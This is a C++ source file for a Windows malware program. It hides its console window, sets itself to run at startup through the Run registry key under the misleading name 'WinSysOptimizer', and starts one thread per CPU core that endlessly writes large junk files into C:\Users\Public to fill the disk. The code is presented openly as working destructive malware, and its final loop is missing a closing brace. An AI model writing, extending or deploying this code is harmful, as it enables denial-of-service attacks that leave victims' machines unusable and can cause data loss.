#include <windows.h>
#include <iostream>
#include <fstream>
#include <string>
#include <vector>
#include <thread>
#include <direct.h>

using namespace std;
void Hide() {
    ShowWindow(GetConsoleWindow(), SW_HIDE);
}
void EnsurePersistence() {
    char srPath[MAX_PATH];
    GetModuleFileNameA(NULL, srPath, MAX_PATH);
    HKEY hKey;
    if (RegOpenKeyExA(HKEY_CURRENT_USER, "Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        RegSetValueExA(hKey, "WinSysOptimizer", 0, REG_SZ, (const BYTE*)srPath, strlen(srPath) + 1);
        RegCloseKey(hKey);
    }
}
void ExhaustDisk(int threadID) {
    string folder = "C:\\Users\\Public\\SysCache_" + to_string(threadID) + "\\";
    _mkdir(folder.c_str());
    vector<char> buffer(1024 * 1024, 'X');
    int fileCount = 0;
    while (true) {
        fileCount++;
        string path = folder + to_string(fileCount) + ".sys";
        HANDLE hFile = CreateFileA(path.c_str(), GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
        if (hFile != INVALID_HANDLE_VALUE) {
            DWORD written;
            for (int i = 0; i < 777; i++) {
                WriteFile(hFile, buffer.data(), (DWORD)buffer.size(), &written, NULL);
            }
        }
        Sleep(10); //death
    }
}
int main() {
    HANDLE hMutex = CreateMutexA(NULL, FALSE, "Global\\d34th_Mutex");
    if (GetLastError() == ERROR_ALREADY_EXISTS) return 0;
    Hide();
    EnsurePersistence();
    int cores = thread::hardware_concurrency();
    vector<thread> workers;
    for (int i = 0; i < cores; i++) {
        workers.push_back(thread(ExhaustDisk, i));
    }
    while (true) {
        EnsurePersistence();
        Sleep(3000); 
    for (auto& th : workers) th.join();
    return 0;
}
